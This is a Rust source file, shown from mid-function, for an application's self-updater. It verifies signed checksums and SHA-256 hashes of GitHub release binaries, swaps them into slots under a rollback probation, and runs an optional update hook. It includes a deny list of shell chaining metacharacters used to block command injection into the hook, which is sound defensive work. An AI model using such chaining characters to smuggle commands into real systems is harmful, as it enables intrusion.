                previous_sha: Some(current_version.clone()),
                current_sha: current_version,
                title: "Sistema al día".to_string(),
                improvements: vec![],
                commit_url: release.html_url,
                notification_sent: false,
            }),
        }
    }

    async fn download_release_asset(&self, asset: &GitHubReleaseAsset) -> Result<Vec<u8>> {
        Ok(self
            .client
            .get(&asset.browser_download_url)
            .timeout(ASSET_DOWNLOAD_TIMEOUT)
            .send()
            .await
            .with_context(|| format!("Fail-closed: failed to download '{}'", asset.name))?
            .error_for_status()
            .with_context(|| format!("Fail-closed: '{}' returned HTTP error", asset.name))?
            .bytes()
            .await
            .with_context(|| format!("Fail-closed: failed to read '{}'", asset.name))?
            .to_vec())
    }

    /// Apply a GitHub Release update (Modalidad B): the signed checksum manifest
    /// and the archive SHA-256 are both verified, fail-closed.
    ///
    /// Stages and swaps the verified candidate into probation, persisting pending release
    /// metadata so the `"success"` notification and `last_known_sha` are emitted only after
    /// the post-restart Sentinel Health Gate commits the update.
    pub async fn apply_release_update(
        &self,
        release: &GitHubRelease,
    ) -> Result<SilentUpdateReport> {
        let (Some(slot_mgr), Some(sentinel)) = (&self.slot_manager, &self.sentinel) else {
            return Err(anyhow!(
                "Release update requires initialized update slots and rollback sentinel"
            ));
        };

        // #4264 H2b: acquire the apply lock BEFORE any download/stage/
        // swap side effect and hold it through probation+swap+launch.
        // Contention suppresses truthfully; acquisition errors fail
        // closed before any network or staging work.
        let _apply_lock = sentinel
            .try_acquire_apply_lock()
            .context("acquire apply lock before release update")?;
        if _apply_lock.is_none() {
            return Ok(self.update_in_progress_report());
        }
        if let Some(suppressed) = self.probation_suppression_report() {
            return Ok(suppressed);
        }

        let target = current_platform_target();
        let asset = select_platform_asset(&release.assets, target).ok_or_else(|| {
            anyhow!(
                "No matching release archive found for target '{}' in release {}",
                target,
                release.tag_name
            )
        })?;

        let (sums_asset, sig_asset) =
            find_signed_checksum_assets(&release.assets).ok_or_else(|| {
                anyhow!(
                    "Fail-closed: release {} has no signed {} (+ .minisig)",
                    release.tag_name,
                    RELEASE_SUMS_ASSET
                )
            })?;
        let sums_bytes = self.download_release_asset(sums_asset).await?;
        let signature_bytes = self.download_release_asset(sig_asset).await?;
        let signature = std::str::from_utf8(&signature_bytes)
            .map_err(|_| anyhow!("Fail-closed: checksum signature is not UTF-8"))?;
        verify_signed_checksums(&sums_bytes, signature, &self.release_public_key)?;
        let sums_text = std::str::from_utf8(&sums_bytes)
            .map_err(|_| anyhow!("Fail-closed: checksum manifest is not UTF-8"))?;
        let expected_sha256 = parse_sha256_for_asset(sums_text, &asset.name)?;

        let archive_bytes = self.download_release_asset(asset).await?;

        verify_sha256_bytes(&archive_bytes, &expected_sha256)?;
        info!(
            "AutoUpdateService: SHA-256 verified for {} ({})",
            asset.name, expected_sha256
        );

        let bin_name = if cfg!(windows) {
            "xavier.exe"
        } else {
            "xavier"
        };
        let binary_bytes = extract_binary_from_archive(&asset.name, &archive_bytes, bin_name)?;

        let staged_path = slot_mgr.stage_binary(&binary_bytes, None)?;
        // Every early return between staging and swap must remove the
        // staged file (#4264 M2): or_remove_staged wraps each step.
        let canary = or_remove_staged(
            slot_mgr.verify_binary_preflight(&staged_path, &["--version"], Duration::from_secs(5)),
            &staged_path,
        )?;
        info!(
            "AutoUpdateService: Modalidad B canary pre-flight PASSED in {}ms",
            canary.duration_ms
        );

        // M2 (#4264): a configured hook that cannot start must fail before
        // the slot swap / Sentinel probation below mutates any state.
        let hook = std::env::var("XAVIER_UPDATE_HOOK").ok();
        let has_hook = hook.is_some();
        or_remove_staged(update_hook_preflight(hook.as_deref()), &staged_path)?;

        or_remove_staged(slot_mgr.seed_active_slot_if_missing(None), &staged_path)?;
        let cand_slot = or_remove_staged(slot_mgr.candidate_slot(), &staged_path)?;
        let active_slot = or_remove_staged(slot_mgr.detect_active_slot(), &staged_path)?;
        // Defence in depth (#4264 H2b): re-check immediately before
        // arming probation; on suppression remove the staged binary and
        // do not swap.
        if let Some(suppressed) = self.probation_suppression_report() {
            if let Err(e) = std::fs::remove_file(&staged_path) {
                if e.kind() != std::io::ErrorKind::NotFound {
                    warn!(
                        "AutoUpdateService: failed to remove staged binary {:?} on probation re-check suppression: {e}",
                        staged_path
                    );
                }
            }
            return Ok(suppressed);
        }
        // Argument order matches SentinelState semantics: active_slot is
        // the candidate slot after the swap, backup_slot the previous slot.
        or_remove_staged(
            sentinel.start_probation(
                &release.tag_name,
                &self.current_version,
                cand_slot.as_str(),
                active_slot.as_str(),
            ),
            &staged_path,
        )?;
        if let Err(err) = slot_mgr.atomic_swap(&staged_path, cand_slot) {
            if let Err(e) = std::fs::remove_file(&staged_path) {
                if e.kind() != std::io::ErrorKind::NotFound {
                    warn!(
                        "AutoUpdateService: failed to remove staged binary {:?} after release swap failure: {e}",
                        staged_path
                    );
                }
            }
            if let Err(restore_err) = sentinel.cancel_probation(
                slot_mgr,
                &format!("release atomic swap failed after probation armed: {err}"),
            ) {
                error!(
                    "AutoUpdateService: FAILED to cancel probation after release swap failure: {restore_err:#}"
                );
            }
            return Err(err);
        }
        info!(
            "AutoUpdateService: Modalidad B atomic swap completed into slot {:?}",
            cand_slot
        );

        let notif_title = format!(
            "Xavier actualizado: {} → {}",
            self.current_version, release.tag_name
        );
        let body = format_release_update_body(release, &self.current_version);
        let improvements = release
            .body
            .as_deref()
            .map(|b| parse_improvements(b).1)
            .unwrap_or_default();

        if let Err(err) = save_pending_release_meta(
            Some(slot_mgr),
            &PendingReleaseMetadata {
                tag_name: release.tag_name.clone(),
                previous_version: self.current_version.clone(),
                title: notif_title.clone(),
                body,
                improvements: improvements.clone(),
                release_url: release.html_url.clone(),
            },
        ) {
            if let Err(restore_err) = sentinel.cancel_probation(
                slot_mgr,
                &format!("failed to persist pending release metadata: {err:#}"),
            ) {
                error!(
                    "AutoUpdateService: FAILED to cancel probation after pending-meta failure: {restore_err:#}"
                );
            }
            return Err(err);
        }

        if let Err(err) = run_update_hook_or_fail(hook, None) {
            // #4264 H1/H1c: the swap/probation/pending-meta above already
            // mutated state, but the hook never launched. Restore the
            // pre-launch state first (previous slot active, probation
            // cancelled without punishment); clear pending meta only AFTER
            // the restore succeeds — if it fails, probation + meta stay
            // armed together for the startup health gate to adjudicate.
            match sentinel.cancel_probation(
                slot_mgr,
                &format!("release update hook launch failed after slot swap: {err}"),
            ) {
                Ok(()) => clear_pending_release_meta(Some(slot_mgr)),
                Err(restore_err) => {
                    error!(
                        "AutoUpdateService: FAILED to restore pre-launch state after release hook launch failure ({err}): {restore_err:#}; sentinel status after failed restore: {} (pending meta kept; probation remains armed only if still InProbation)",
                        match sentinel.load_state_checked() {
                            Ok(s) => format!("{:?}", s.status),
                            Err(e) => format!("unknown ({e:#})"),
                        }
                    );
                }
            }
            warn!("AutoUpdateService: {err}");
            return Err(err);
        }
        if !has_hook
            && std::env::var("XAVIER_UPDATE_EXIT_ON_SWAP")
                .map(|v| v == "1" || v.eq_ignore_ascii_case("true"))
                .unwrap_or(false)
        {
            info!(
                "AutoUpdateService: Triggering controlled exit for systemd restart into new slot"
            );
            exit_soon();
        } else if !has_hook && cfg!(all(windows, not(test))) {
            let previous_bin = slot_mgr.slot_binary_path(active_slot);
            if let Err(err) =
                relaunch::spawn_supervisor(&previous_bin, slot_mgr.active_binary_path())
            {
                match sentinel
                    .cancel_probation(slot_mgr, &format!("supervisor did not start: {err:#}"))
                {
                    Ok(()) => clear_pending_release_meta(Some(slot_mgr)),
                    Err(e) => error!("AutoUpdateService: FAILED to cancel probation: {e:#}"),
                }
                return Err(err);
            }
            info!("AutoUpdateService: Restarting into {}", release.tag_name);
            exit_soon();
        }

        Ok(SilentUpdateReport {
            status: "staged_probation".to_string(),
            applied: false,
            hook_dispatched: has_hook,
            previous_sha: Some(self.current_version.clone()),
            current_sha: release.tag_name.clone(),
            title: notif_title,
            improvements,
            commit_url: release.html_url.clone(),
            notification_sent: false,
        })
    }

    /// Notify a new release without installing it.
    pub async fn notify_if_available(&self) -> Result<bool> {
        let release = self.fetch_latest_release().await?;
        let UpdateStatus::UpdateAvailable { .. } =
            self.compare_versions_with_url(&release.tag_name, String::new())
        else {
            return Ok(false);
        };
        let mut body = format!(
            "Tienes la {} y ya está disponible la {}.",
            self.current_version, release.tag_name
        );
        push_release_notes(&mut body, &release);
        Ok(self
            .notify_once(
                &format!("available:{}", release.tag_name),
                &format!("Xavier {} disponible", release.tag_name),
                &body,
                "info",
            )
            .await)
    }

    /// Notify a rollback or quarantine recorded by the Sentinel, once per failure.
    /// Runs at daemon start because the rejected candidate cannot do it itself.
    pub async fn notify_recorded_failure(&self) -> bool {
        let Some(sentinel) = &self.sentinel else {
            return false;
        };
        let state = sentinel.load_state();
        let consequence = match state.status {
            SentinelStatus::RolledBack => "Se reintentará en la próxima comprobación.",
            SentinelStatus::Quarantined => {
                "Las actualizaciones quedan en pausa durante 2 horas tras varios fallos."
            }
            _ => return false,
        };
        let reason = state.last_error.as_deref().unwrap_or("desconocido");
        self.notify_once(
            &format!(
                "reverted:{}:{}",
                state.candidate_sha, state.consecutive_failures
            ),
            &format!("Actualización a {} revertida", state.candidate_sha),
            &format!(
                "Xavier ha vuelto a la versión {}.\nMotivo: {reason}\n{consequence}",
                state.previous_sha
            ),
            "warning",
        )
        .await
    }

    /// Whether a restarted candidate is waiting for its Health Gate.
    pub fn in_probation(&self) -> bool {
        self.sentinel
            .as_ref()
            .is_some_and(|s| s.load_state().status == SentinelStatus::InProbation)
    }

    /// Send an update notification unless `key` was already the last one of its kind.
    async fn notify_once(&self, key: &str, title: &str, body: &str, severity: &str) -> bool {
        let kind = key.split(':').next().unwrap_or(key);
        let marker = self
            .slot_manager
            .as_ref()
            .map(|m| m.config().base_dir.join(format!(".update_notified_{kind}")));
        if let Some(path) = &marker {
            if std::fs::read_to_string(path).is_ok_and(|last| last == key) {
                return false;
            }
        }
        send_desktop_notification(title, body);
        if let Err(e) = crate::notifications::NOTIFICATIONS
            .notify(
                crate::notifications::IslandId::System,
                title,
                body,
                severity,
            )
            .await
        {
            warn!("AutoUpdateService: update notification failed: {e}");
            return false;
        }
        if let Some(path) = &marker {
            if let Err(e) = std::fs::write(path, key) {
                warn!("AutoUpdateService: could not record the notification: {e}");
            }
        }
        true
    }

    /// Safely executes a custom update hook command.
    ///
    /// Eliminates raw shell string injection (SEC-03) by rejecting dangerous shell
    /// chaining metacharacters, tokenizing into program and arguments respecting quotes,
    /// and spawning the process directly without an intermediary shell.
    pub fn execute_update_hook(hook_cmd: &str) -> Option<u32> {
        execute_update_hook(hook_cmd)
    }
}

impl Default for AutoUpdateService {
    fn default() -> Self {
        Self::new()
    }
}

/// Dangerous shell chaining metacharacters rejected to prevent command injection (SEC-03).
pub const DANGEROUS_SHELL_METACHARS: &[&str] = &[";", "&&", "||", "|", "`", "$("];

/// Validates that `hook_cmd` does not contain dangerous shell chaining metacharacters
/// and tokenizes it into program and argument tokens respecting quotes.
pub fn validate_and_tokenize_hook(hook_cmd: &str) -> Result<Vec<String>, String> {
    let trimmed = hook_cmd.trim();
    if trimmed.is_empty() {
        return Err("Hook command string is empty".to_string());
    }

    for metachar in DANGEROUS_SHELL_METACHARS {
        if trimmed.contains(metachar) {
            return Err(format!(
                "dangerous shell metacharacter '{}' detected",
                metachar
            ));
        }
    }

    tokenize_command(trimmed)
}

/// Tokenizes a command line string into program and arguments respecting single and double quotes.
/// On Windows a backslash is the path separator, so it only escapes a quote.
pub fn tokenize_command(cmd: &str) -> Result<Vec<String>, String> {
    tokenize_command_with(cmd, cfg!(windows))
}

fn tokenize_command_with(cmd: &str, windows_paths: bool) -> Result<Vec<String>, String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_token = false;
    let mut in_single_quote = false;
    let mut in_double_quote = false;
    let mut chars = cmd.chars().peekable();

    while let Some(c) = chars.next() {
        match c {
            '\\' if windows_paths && chars.peek() != Some(&'"') => {
                in_token = true;
                current.push('\\');
            }
            '\\' if !in_single_quote => {
                in_token = true;
                if let Some(next_c) = chars.next() {
                    current.push(next_c);
                } else {
                    current.push('\\');
                }
            }
            '\'' if !in_double_quote => {
                in_token = true;
                in_single_quote = !in_single_quote;
            }
            '"' if !in_single_quote => {
                in_token = true;
                in_double_quote = !in_double_quote;
            }
            c if c.is_whitespace() && !in_single_quote && !in_double_quote => {
                if in_token {
                    tokens.push(std::mem::take(&mut current));
                    in_token = false;
                }
            }
            c => {
                in_token = true;
                current.push(c);
            }
        }
    }

    if in_single_quote || in_double_quote {
        return Err("Unclosed quote in command string".to_string());
    }

    if in_token {
        tokens.push(current);
    }

    if tokens.is_empty() {
        return Err("Empty command string".to_string());
    }

    Ok(tokens)
}

/// True when the program can actually be executed: an absolute or relative path
/// must exist, a bare name is looked up in PATH. `systemd-run` accepts a unit even
/// when its program does not exist, so this check is what keeps the fail-closed
/// guarantee when the hook is detached.
fn program_resolves(program: &str) -> bool {
    if program.contains('/') || (cfg!(windows) && program.contains('\\')) {
        return is_executable_file(std::path::Path::new(program));
    }
    find_bare_program_in_path(program).is_some()
}

/// Parses a Windows `PATHEXT` value (e.g. `.EXE;.CMD;.BAT;.COM`) into its
/// individual extensions, dropping empty entries.
fn parse_pathext(raw: &str) -> Vec<String> {
    raw.split(';')
        .map(|ext| ext.trim().to_string())
        .filter(|ext| !ext.is_empty())
        .collect()
}

/// Finds a bare program name in `dirs`. When the name has no extension, each
/// extension in `extensions` (the caller passes the parsed `PATHEXT` list on
/// Windows) is also tried, so `deploy-hook` resolves `deploy-hook.cmd`.
/// Pure with respect to its inputs: the directory list and extension list are
/// passed in instead of read from the environment, which keeps it testable on
/// any platform. An exact extensionless match still wins per directory, and a
/// name that already carries an extension is only tried verbatim.
fn find_bare_program_in_path_dirs(
    program: &str,
    dirs: &[PathBuf],
    extensions: &[String],
) -> Option<PathBuf> {
    let has_extension = Path::new(program).extension().is_some();
    for dir in dirs {
        let exact = dir.join(program);
        if is_executable_file(&exact) {
            return Some(exact);
        }
        if has_extension {
            continue;
        }
        for ext in extensions {
            let ext = ext.trim();
            if ext.is_empty() {
                continue;
            }
            let ext_with_dot = if let Some(stripped) = ext.strip_prefix('.') {
                format!(".{stripped}")
            } else {
                format!(".{ext}")
            };
            let candidate = dir.join(format!("{program}{ext_with_dot}"));
            if is_executable_file(&candidate) {
                return Some(candidate);
            }
            // Windows is case-insensitive, so `.CMD` in PATHEXT matches a
            // `deploy-hook.cmd` file there; on a case-sensitive filesystem
            // retry with the lowercased extension so the same lookup works.
            let lower = ext_with_dot.to_ascii_lowercase();
            if lower != ext_with_dot {
                let candidate = dir.join(format!("{program}{lower}"));
                if is_executable_file(&candidate) {
                    return Some(candidate);
                }
            }
        }
    }
    None
}

/// Production lookup for a bare hook name: `PATH` from the environment, plus
/// `PATHEXT` extensions on Windows only (empty elsewhere).
fn find_bare_program_in_path(program: &str) -> Option<PathBuf> {
    let paths = std::env::var_os("PATH")?;
    let dirs: Vec<PathBuf> = std::env::split_paths(&paths).collect();
    #[cfg(windows)]
    let extensions = std::env::var("PATHEXT")
        .map(|raw| parse_pathext(&raw))
        .unwrap_or_default();
    #[cfg(not(windows))]
    let extensions: Vec<String> = Vec::new();
    find_bare_program_in_path_dirs(program, &dirs, &extensions)
}

/// A hook is only usable when it is a regular file with an execute bit. Checking
/// `is_file()` alone let a 0644 script pass, which is the exact defect that kept
/// this node on the old binary: `systemd-run` reports a successful start on fork
/// even when the command cannot be executed.
fn is_executable_file(path: &std::path::Path) -> bool {
    let Ok(meta) = std::fs::metadata(path) else {
        return false;
    };
    if !meta.is_file() {
        return false;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        if meta.permissions().mode() & 0o111 == 0 {
            return false;
        }
    }
    true
}

/// Like [`execute_update_hook`], but detaches the hook from this process's cgroup
/// when a user systemd bus is available, and refuses a program that cannot run.
fn execute_update_hook_detached(hook_cmd: &str, target_sha: Option<&str>) -> bool {
    let tokens = match validate_and_tokenize_hook(hook_cmd) {
        Ok(tokens) => tokens,
        Err(err) => {
            warn!("XAVIER_UPDATE_HOOK rejected: {err}: hook_cmd='{hook_cmd}'");
            return false;
        }
    };
    let program = tokens[0].clone();
    let args = tokens[1..].to_vec();
    if !program_resolves(&program) {
        warn!("XAVIER_UPDATE_HOOK program cannot be executed: '{program}'");
        return false;
    }
    let detached = systemd_run_available();
    let unit = format!(
        "xavier-update-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0)
    );
    info!(
        "Executing custom update hook: program='{}', arg_count={}, detached={detached}",
        program,
        args.len()
    );
    let mut command = build_hook_command(detached, &unit, &program, &args, target_sha);
    if detached {
        // Type=exec returns once the unit's command has been executed, so a
        // permission or exec failure is visible here; the unit keeps running.
        match command.status() {
            Ok(status) if status.success() => {
                info!("Update hook started as unit '{unit}' (program='{program}')");
                true
            }
            Ok(status) => {
                warn!(
                    "Update hook unit '{unit}' could not start: systemd-run exited with {status}"
                );
                false
            }
            Err(err) => {
                warn!("Update hook unit '{unit}' could not start: {err}");
                false
            }
        }
    } else {
        // No user bus: run it directly. Only the start can be observed here.
        match command.spawn() {
            Ok(child) => {
                info!(
                    "Update hook spawned directly: program='{}', child_pid={}",
                    program,
                    child.id()
                );
                true
            }
            Err(err) => {
                warn!("Failed to spawn custom update hook '{program}': {err}");
                false
            }
        }
    }
}

/// Release staging cleanup (#4264 M2): on error, remove the staged binary
/// so early returns between `stage_binary` and `atomic_swap` cannot leak
/// timestamped staging files. Unlink failures are logged (except a benign
/// already-gone race) instead of silently ignored.
fn or_remove_staged<T>(result: Result<T>, staged: &Path) -> Result<T> {
    if result.is_err() {
        if let Err(e) = std::fs::remove_file(staged) {
            if e.kind() != std::io::ErrorKind::NotFound {
                warn!(
                    "AutoUpdateService: failed to remove staged binary {:?} after error: {e}",
                    staged
                );
            }
        }
    }
    result
}

/// Fail-closed pre-flight for the configured update hook: tokenization and
/// program resolution (exists, has an exec bit, or is on PATH). Runs before
/// any slot swap / Sentinel state change so an unstartable hook cannot
/// consume swaps across retry ticks (#4264 M2). A missing hook is fine.
fn update_hook_preflight(hook_cmd: Option<&str>) -> Result<()> {
    let Some(cmd) = hook_cmd else {
        return Ok(());
    };
    let tokens = validate_and_tokenize_hook(cmd).map_err(|e| {
        anyhow!("update hook preflight failed ({cmd}): {e}; the update was not applied")
    })?;
    if !program_resolves(&tokens[0]) {
        return Err(anyhow!(
            "update hook preflight failed ({cmd}): program '{}' cannot be executed; the update was not applied",
            tokens[0]
        ));
    }
    Ok(())
}

/// Runs the configured update hook and fails when it cannot even be spawned.
///
/// The hook is the step that installs and restarts the daemon. Reporting the
/// update as applied when it never started left the node on the old binary while
/// the last-known SHA advanced, so it never retried (seen on 2026-12-09: the hook
/// was not executable and every cycle still logged "Silent update applied").
fn run_update_hook_or_fail(
    hook_cmd: Option<String>,
    target_sha: Option<&str>,
) -> anyhow::Result<()> {
    let Some(cmd) = hook_cmd else {
        return Ok(());
    };
    if execute_update_hook_detached(&cmd, target_sha) {
        Ok(())
    } else {
        Err(anyhow::anyhow!(
            "update hook could not be started ({cmd}); the update was not applied"
        ))
    }
}

/// Minimum systemd major version whose `systemd-run` accepts
/// `--property=Type=exec`. Older releases reject the property (or silently
/// lose the fail-closed exec check), so they must never be used detached.
const MIN_SYSTEMD_RUN_MAJOR: u32 = 254;

/// Parses the major version from the first line of `systemd-run --version`
/// output: `systemd 256 (256.7)` yields `Some(256)`. Anything else (empty,
/// malformed, or a different program) yields `None`.
fn parse_systemd_major_version(output: &str) -> Option<u32> {
    let first_line = output.lines().next()?;
    let mut tokens = first_line.split_whitespace();
    if tokens.next()? != "systemd" {
        return None;
    }
    let version = tokens.next()?;
    let major = version.split('.').next()?;
    if major.is_empty() || !major.chars().all(|c| c.is_ascii_digit()) {
        return None;
    }
    major.parse().ok()
}

/// True when `systemd-run --version` output parses to a major version at or
/// above [`MIN_SYSTEMD_RUN_MAJOR`]. Unparseable output is never eligible
/// (fail closed).
fn systemd_run_version_eligible(output: &str) -> bool {
    matches!(parse_systemd_major_version(output), Some(major) if major >= MIN_SYSTEMD_RUN_MAJOR)
}

/// True when the hook can be launched as its own transient systemd unit.
/// Requires a user bus and a `systemd-run` new enough for `Type=exec`
/// (>= [`MIN_SYSTEMD_RUN_MAJOR`]); an older or unparseable version is treated
/// as unavailable so `--property=Type=exec` is never passed to it.
fn systemd_run_available() -> bool {
    if std::env::var_os("XDG_RUNTIME_DIR").is_none() {
        return false;
    }
    let output = match std::process::Command::new("systemd-run")
        .arg("--version")
        .output()
    {
        Ok(output) if output.status.success() => output,
        Ok(output) => {
            warn!(
                "systemd-run --version exited with {}; treating systemd-run as unavailable",
                output.status
            );
            return false;
        }
        Err(err) => {
            warn!("systemd-run --version could not be run ({err}); treating systemd-run as unavailable");
            return false;
        }
    };
    let version_output = String::from_utf8_lossy(&output.stdout);
    if systemd_run_version_eligible(&version_output) {
        return true;
    }
    match parse_systemd_major_version(&version_output) {
        Some(major) => warn!(
            "systemd-run major version {major} is below the minimum {MIN_SYSTEMD_RUN_MAJOR} required for --property=Type=exec; treating systemd-run as unavailable"
        ),
        None => warn!(
            "could not parse systemd-run --version output '{version_output}'; treating systemd-run as unavailable (minimum major {MIN_SYSTEMD_RUN_MAJOR})"
        ),
    }
    false
}

/// Builds the command that starts the update hook.
///
/// The hook stops and restarts the service it was spawned from, and the unit uses
/// `KillMode=mixed`: a plain child dies with the cgroup before it can install the
/// new binary (observed on 2026-12-09: the deploy stopped the service and systemd
/// killed the hook mid-install, leaving the node down). When a user bus is
/// available the hook runs as a transient unit, outside this cgroup.
fn build_hook_command(
    use_systemd_run: bool,
    unit: &str,
    program: &str,
    args: &[String],
    target_sha: Option<&str>,
) -> std::process::Command {
    if use_systemd_run {
        let mut cmd = std::process::Command::new("systemd-run");
        cmd.args([
            "--user",
            "--collect",
            "--quiet",
            // Type=exec makes systemd-run wait until the command is actually
            // executed, so a non-executable or missing program fails here
            // instead of being reported as a successful start.
            "--property=Type=exec",
            "--same-dir",
            "--expand-environment=no",
        ]);
        if let Some(sha) = target_sha {
            // systemd-run does not forward the client's environment to the unit.
            // This MUST come before the `--` separator: after it, systemd-run
            // passes it to the program as an argument instead of setting the
            // unit's environment (observed on 2026-12-09).
            cmd.arg(format!("--setenv=XAVIER_TARGET_SHA={sha}"));
            cmd.env("XAVIER_TARGET_SHA", sha);
        }
        cmd.arg(format!("--unit={unit}"))
            .arg("--")
            .arg(program)
            .args(args);
        cmd
    } else {
        let mut cmd = std::process::Command::new(program);
        cmd.args(args);
        if let Some(sha) = target_sha {
            cmd.env("XAVIER_TARGET_SHA", sha);
        }
        cmd
    }
}

/// Safely executes an update hook command without invoking an intermediary shell.
/// Rejects commands containing shell chaining metacharacters, tokenizes arguments,
/// and executes the program directly with its argument slice.
pub fn execute_update_hook(hook_cmd: &str) -> Option<u32> {
    match validate_and_tokenize_hook(hook_cmd) {
        Ok(tokens) => {
            let program = &tokens[0];
            let args = &tokens[1..];
            info!(
                "Executing custom update hook: program='{}', arg_count={}, args={:?}",
                program,
                args.len(),
                args
            );

            match std::process::Command::new(program).args(args).spawn() {
                Ok(child) => {
                    let child_pid = child.id();
                    info!(
                        "Update hook spawned successfully: program='{}', arg_count={}, child_pid={}",
                        program,
                        args.len(),
                        child_pid
                    );
                    Some(child_pid)
                }
                Err(err) => {
                    warn!(
                        "Failed to spawn custom update hook program '{}' (arg_count={}): {}",
                        program,
                        args.len(),
                        err
                    );
                    None
                }
            }
        }
        Err(err) => {
            warn!(
                "XAVIER_UPDATE_HOOK rejected: {}: hook_cmd='{}'",
                err, hook_cmd
            );
            None
        }
    }
}

/// Parse commit message into a headline title and extracted bullet-point improvements.
pub fn parse_improvements(message: &str) -> (String, Vec<String>) {
    let lines: Vec<&str> = message
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty())
        .collect();
    if lines.is_empty() {
        return ("Actualización del sistema".to_string(), vec![]);
    }

    let title = lines[0].to_string();
    let mut improvements = Vec::new();

    for line in &lines[1..] {
        if line.contains("Full Changelog") {
            continue;
        }
        if line.starts_with('-') || line.starts_with('*') || line.starts_with('•') {
            let clean = line.trim_start_matches(['-', '*', '•', ' ']);
            if !clean.is_empty() {
                improvements.push(clean.to_string());
            }
        } else if line.starts_with("feat")
            || line.starts_with("fix")
            || line.starts_with("perf")
            || line.starts_with("refactor")
            || line.starts_with("docs")
        {
            improvements.push(line.to_string());
        }
    }

    if improvements.is_empty() && title.contains(':') {
        improvements.push(title.clone());
    }

    (title, improvements)
}

/// Canonical documentation links for technical sections in the repository.
pub const DOC_LINK_VERSIONING: &str =
    "https://github.com/southwest-ai-labs/xavier/blob/main/docs/SWAL_VERSIONING.md";
pub const DOC_LINK_MAIN_DOCS: &str = "https://github.com/southwest-ai-labs/xavier/tree/main/docs";
pub const DOC_LINK_SRS_REQUIREMENTS: &str =
    "https://github.com/southwest-ai-labs/xavier/blob/main/docs/SRS/REQUIREMENTS.md";
pub const DOC_LINK_SECURITY_AUDIT: &str =
    "https://github.com/southwest-ai-labs/xavier/blob/main/docs/adr/ADR-035-trunk-based-ship-show-ask.md";
pub const DOC_LINK_VECTOR_MEMORY: &str =
    "https://github.com/southwest-ai-labs/xavier/blob/main/docs/reference/ENV_VARS.md";

/// Parse conventional commit type and scope from title or commit line.
/// e.g. "feat(ui): responsive configuration panel" -> (Some("feat"), Some("ui"))
/// "fix: broken link" -> (Some("fix"), None)
pub fn parse_conventional_type_and_scope(text: &str) -> (Option<String>, Option<String>) {
    let trimmed = text.trim();
    if let Some(colon_pos) = trimmed.find(':') {
        let prefix = trimmed[..colon_pos].trim();
        if let Some(open) = prefix.find('(') {
            if let Some(close) = prefix.find(')') {
                if open < close {
                    let commit_type = prefix[..open].trim().to_lowercase();
                    let scope = prefix[open + 1..close].trim().to_lowercase();
                    return (Some(commit_type), Some(scope));
                }
            }
        }
        let commit_type = prefix.to_lowercase();
        return (Some(commit_type), None);
    }
    (None, None)
}

/// Resolves technical documentation links according to conventional commit types and scopes:
/// - Features / core -> SWAL_VERSIONING.md and docs/
/// - UI / frontend -> SRS/REQUIREMENTS.md
/// - Security / audit -> ADR-035-trunk-based-ship-show-ask.md
/// - Vector / memory -> reference/ENV_VARS.md
/// - Default doc link -> docs/
pub fn resolve_doc_links(commit_title: &str) -> Vec<String> {
    let mut links = Vec::new();
    let (commit_type, commit_scope) = parse_conventional_type_and_scope(commit_title);
    let t = commit_type.as_deref().unwrap_or("");
    let s = commit_scope.as_deref().unwrap_or("");

    let is_ui = s.contains("ui")
        || s.contains("frontend")
        || s.contains("panel")
        || s.contains("web")
        || t == "ui"
        || t == "frontend";

    let is_sec = s.contains("sec")
        || s.contains("security")
        || s.contains("audit")
        || s.contains("auth")
        || t == "sec"
        || t == "security"
        || t == "audit";

    let is_vec = s.contains("vector")
        || s.contains("memory")
        || s.contains("sqlite-vec")
        || s.contains("vec")
        || s.contains("embedding")
        || t == "vector"
        || t == "memory";

    let is_feat_core = t == "feat" || t == "feature" || s.contains("core");

    if is_ui {
        let link = DOC_LINK_SRS_REQUIREMENTS.to_string();
        if !links.contains(&link) {
            links.push(link);
        }
    }
    if is_sec {
        let link = DOC_LINK_SECURITY_AUDIT.to_string();
        if !links.contains(&link) {
            links.push(link);
        }
    }
    if is_vec {
        let link = DOC_LINK_VECTOR_MEMORY.to_string();
        if !links.contains(&link) {
            links.push(link);
        }
    }
    if is_feat_core {
        let l1 = DOC_LINK_VERSIONING.to_string();
        let l2 = DOC_LINK_MAIN_DOCS.to_string();
        if !links.contains(&l1) {
            links.push(l1);
        }
        if !links.contains(&l2) {
            links.push(l2);
        }
    }

    if links.is_empty() {
        links.push(DOC_LINK_MAIN_DOCS.to_string());
    }

    links
}

/// Formats a rich, user-friendly changelog message with improvements,
/// relevant technical documentation links, and direct commit link.
pub fn format_update_body(branch: &str, commit: &MainCommitInfo) -> String {
    let mut body = format!(
        "Se aplicaron las siguientes mejoras desde {}:\n• {}",
        branch, commit.title
    );
    for imp in &commit.improvements {
        if imp != &commit.title {
            body.push_str(&format!("\n• {}", imp));
        }
    }

    let doc_links = resolve_doc_links(&commit.title);
    if !doc_links.is_empty() {
        body.push_str("\n\nDocumentación técnica:");
        for link in doc_links {
            body.push_str(&format!("\n• {}", link));
        }
    }

    let direct_commit_link = if !commit.commit_url.is_empty() {
        commit.commit_url.clone()
    } else {
        format!(
            "https://github.com/southwest-ai-labs/xavier/commit/{}",
            commit.sha
        )
    };
    body.push_str(&format!("\n\nDetalles del commit: {}", direct_commit_link));

    body
}

/// Sends a native desktop notification via `notify-send` on Linux if available.
/// Executes non-blocking and behaves safely even if `notify-send` is absent or succeeds.
pub fn send_desktop_notification(title: &str, body: &str) -> bool {
    send_desktop_notification_with_bin("notify-send", title, body)
}

/// Helper allowing a specified binary for desktop notification delivery (for testing and extensibility).
pub fn send_desktop_notification_with_bin(bin: &str, title: &str, body: &str) -> bool {
    #[cfg(target_os = "linux")]
    {
        match std::process::Command::new(bin)
            .arg("-a")
            .arg("Xavier")
            .arg(title)
            .arg(body)
            .spawn()
        {
            Ok(mut child) => {
                std::thread::spawn(move || {
                    let _ = child.wait();
                });
                true
            }
            Err(e) => {
                tracing::debug!("Native desktop notification ({}) unavailable: {}", bin, e);
                false
            }
        }
    }
    #[cfg(windows)]
    {
        let _ = bin;
        windows_toast(title, body)
    }
    #[cfg(not(any(target_os = "linux", windows)))]
    {
        let _ = (bin, title, body);
        false
    }
}

/// Show a toast through the WinRT API that ships with Windows PowerShell.
/// The text travels in environment variables, never in the script.
#[cfg(windows)]
